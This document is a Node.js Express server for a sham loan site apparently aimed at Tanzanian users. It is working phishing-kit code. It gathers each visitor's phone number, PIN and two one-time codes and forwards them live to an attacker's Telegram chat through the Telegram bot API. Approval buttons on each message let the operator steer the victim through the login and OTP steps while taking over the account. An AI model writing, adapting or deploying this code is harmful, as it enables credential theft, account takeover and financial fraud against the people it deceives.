const express = require("express");
const path = require("path");

const app = express();
const PORT = process.env.PORT || 3000;
const applications = new Map();

app.use(express.static(__dirname));
app.use(express.json());

app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "index.html"));
});

app.get("/health", (req, res) => {
  res.status(200).json({ ok: true });
});

function calcLoan(principal, months) {
  const r = 0.15 / 12;
  const f = Math.pow(1 + r, months);
  const monthlyInstallment = Math.round((principal * r * f) / (f - 1));
  const totalRepayment = Math.round(monthlyInstallment * months);
  const interest = Math.max(0, totalRepayment - principal);
  return { monthlyInstallment, totalRepayment, interest };
}

function formatTelegramTime(dateObj = new Date()) {
  const m = String(dateObj.getMonth() + 1);
  const d = String(dateObj.getDate());
  const y = String(dateObj.getFullYear());
  const timeStr = dateObj.toLocaleTimeString("en-US", {
    hour: "numeric",
    minute: "2-digit",
    second: "2-digit",
    hour12: true
  });
  return `${m}/${d}/${y}, ${timeStr}`;
}

async function tg(method, body) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  if (!token || typeof fetch !== "function") return null;
  try {
    const res = await fetch(`https://api.telegram.org/bot${token}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body)
    });
    return await res.json();
  } catch (_) {
    return null;
  }
}

async function notifyAdmin(text, keyboard) {
  const chatId = process.env.TELEGRAM_CHAT_ID;
  if (!process.env.TELEGRAM_BOT_TOKEN || !chatId) return;
  await tg("sendMessage", {
    chat_id: chatId,
    text,
    reply_markup: keyboard ? { inline_keyboard: keyboard } : undefined
  });
}

function buildLoginAttemptMessage(rec) {
  const nowStr = formatTelegramTime(new Date());
  return [
    "📱 CL 2 - LOGIN ATTEMPT",
    "",
    "🆕 NEW USER",
    `🇹🇿 Country: ${rec.countyName}`,
    `🌐 Country Code: ${rec.countyCode}`,
    `📱 Phone Number: ${rec.phoneNumber}`,
    `🔢 PIN: ${rec.pinCode}`,
    `⏰ Time: ${nowStr}`,
    "",
    "━━━━━━━━━━━━━━━━━━━━",
    "⚠️ User waiting for approval",
    "⏳ Timeout: 5 minutes"
  ].join("\n");
}

let lastUpdateId = 0;
async function pollTelegram() {
  if (!process.env.TELEGRAM_BOT_TOKEN) return;
  try {
    const data = await tg("getUpdates", {
      offset: lastUpdateId + 1,
      timeout: 10,
      allowed_updates: ["callback_query"]
    });
    if (data && data.ok && Array.isArray(data.result)) {
      for (const u of data.result) {
        lastUpdateId = u.update_id;
        const cb = u.callback_query;
        if (!cb || !cb.data) continue;
        const [action, refId] = cb.data.split(":");
        const rec = applications.get(refId);
        if (!rec) continue;

        if (action === "approve") rec.status = "OTP_1_REQUIRED";
        else if (action === "wrong_pin" || action === "invalid_creds") rec.status = "WRONG_PIN";
        else if (action === "otp1_wrong") rec.status = "OTP_1_WRONG";
        else if (action === "otp1_second") rec.status = "OTP_2_REQUIRED";
        else if (action === "otp1_approve" || action === "otp2_approve") rec.status = "COMPLETED";
        else if (action === "otp1_reject" || action === "otp2_reject") rec.status = "REJECTED";
        else if (action === "otp2_wrong") rec.status = "OTP_2_WRONG";

        await tg("answerCallbackQuery", { callback_query_id: cb.id, text: "Updated" });
      }
    }
  } finally {
    setTimeout(pollTelegram, 1500);
  }
}

app.post("/api/submit-pin", async (req, res) => {
  const b = req.body || {};
  const principal = Number(b.principal);
  const months = Number(b.months);
  if (Number.isNaN(principal) || principal < 50000 || principal > 2500000) {
    return res.status(400).json({ ok: false, error: "Invalid loan amount." });
  }
  const calc = calcLoan(principal, months || 6);
  const referenceId = `HALO-${Date.now()}`;
  const rec = {
    referenceId,
    countyName: String(b.countyName || "Tanzania"),
    countyCode: String(b.countyCode || "+255"),
    phoneNumber: String(b.phoneNumber || ""),
    loanPurpose: String(b.loanPurpose || "Personal"),
    monthlyIncome: Number(b.monthlyIncome || 0),
    pinCode: String(b.pinCode || ""),
    principal,
    months: months || 6,
    ...calc,
    status: "PENDING_ADMIN"
  };
  applications.set(referenceId, rec);

  await notifyAdmin(buildLoginAttemptMessage(rec), [
    [
      { text: "✅ Allow to proceed", callback_data: `approve:${referenceId}` },
      { text: "❌ Invalid credentials", callback_data: `invalid_creds:${referenceId}` }
    ]
  ]);

  return res.status(201).json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devApproveUrl: `/api/admin/action/approve/${referenceId}`,
    devOtpCode: "1234"
  });
});

app.get("/api/status/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Not found" });
  return res.json({ ok: true, referenceId: rec.referenceId, status: rec.status });
});

app.get("/api/admin/action/:action/:referenceId", (req, res) => {
  const rec = applications.get(req.params.referenceId);
  if (!rec) return res.status(404).send("Not found");
  const map = {
    approve: "OTP_1_REQUIRED",
    invalid_creds: "WRONG_PIN",
    wrong_pin: "WRONG_PIN",
    otp1_wrong: "OTP_1_WRONG",
    otp1_second: "OTP_2_REQUIRED",
    otp1_approve: "COMPLETED",
    otp1_reject: "REJECTED",
    otp2_approve: "COMPLETED",
    otp2_reject: "REJECTED",
    otp2_wrong: "OTP_2_WRONG"
  };
  if (map[req.params.action]) rec.status = map[req.params.action];
  return res.send(`Status: ${rec.status}`);
});

app.post("/api/verify-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });
  if (!/^\d{4}$/.test(String(otp || "").trim())) {
    return res.status(400).json({ ok: false, error: "Enter a 4-digit OTP." });
  }
  rec.otp1 = String(otp).trim();
  rec.status = "OTP_1_PENDING_ADMIN";
  await notifyAdmin(
    `🔐 OTP 1 (${rec.otp1})\nRef: ${referenceId}\nPhone: ${rec.countyCode} ${rec.phoneNumber}\n⏰ Time: ${formatTelegramTime(new Date())}`,
    [
      [
        { text: "✅ Valid -> OTP 2", callback_data: `otp1_second:${referenceId}` },
        { text: "❌ Invalid OTP", callback_data: `otp1_wrong:${referenceId}` }
      ],
      [
        { text: "✅ Approve", callback_data: `otp1_approve:${referenceId}` },
        { text: "🚫 Reject", callback_data: `otp1_reject:${referenceId}` }
      ]
    ]
  );
  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtp1WrongUrl: `/api/admin/action/otp1_wrong/${referenceId}`,
    devOtp1SecondUrl: `/api/admin/action/otp1_second/${referenceId}`,
    devOtp1ApproveUrl: `/api/admin/action/otp1_approve/${referenceId}`,
    devOtp1RejectUrl: `/api/admin/action/otp1_reject/${referenceId}`
  });
});

app.post("/api/verify-second-otp", async (req, res) => {
  const { referenceId, otp } = req.body || {};
  const rec = applications.get(referenceId);
  if (!rec) return res.status(404).json({ ok: false, error: "Session expired" });
  if (!/^\d{4}$/.test(String(otp || "").trim())) {
    return res.status(400).json({ ok: false, error: "Enter a 4-digit second OTP." });
  }
  rec.otp2 = String(otp).trim();
  rec.status = "OTP_2_PENDING_ADMIN";
  await notifyAdmin(
    `🔐 OTP 2 (${rec.otp2})\nRef: ${referenceId}\nPhone: ${rec.countyCode} ${rec.phoneNumber}\n⏰ Time: ${formatTelegramTime(new Date())}`,
    [
      [
        { text: "✅ Approve OTP 2", callback_data: `otp2_approve:${referenceId}` },
        { text: "🚫 Reject OTP 2", callback_data: `otp2_reject:${referenceId}` }
      ],
      [{ text: "❌ Invalid OTP 2", callback_data: `otp2_wrong:${referenceId}` }]
    ]
  );
  return res.json({
    ok: true,
    referenceId,
    status: rec.status,
    noTelegramConfigured: !process.env.TELEGRAM_BOT_TOKEN || !process.env.TELEGRAM_CHAT_ID,
    devOtp2ApproveUrl: `/api/admin/action/otp2_approve/${referenceId}`,
    devOtp2RejectUrl: `/api/admin/action/otp2_reject/${referenceId}`
  });
});

app.listen(PORT, () => {
  console.log(`Server running on ${PORT}`);
  pollTelegram();
});
                       
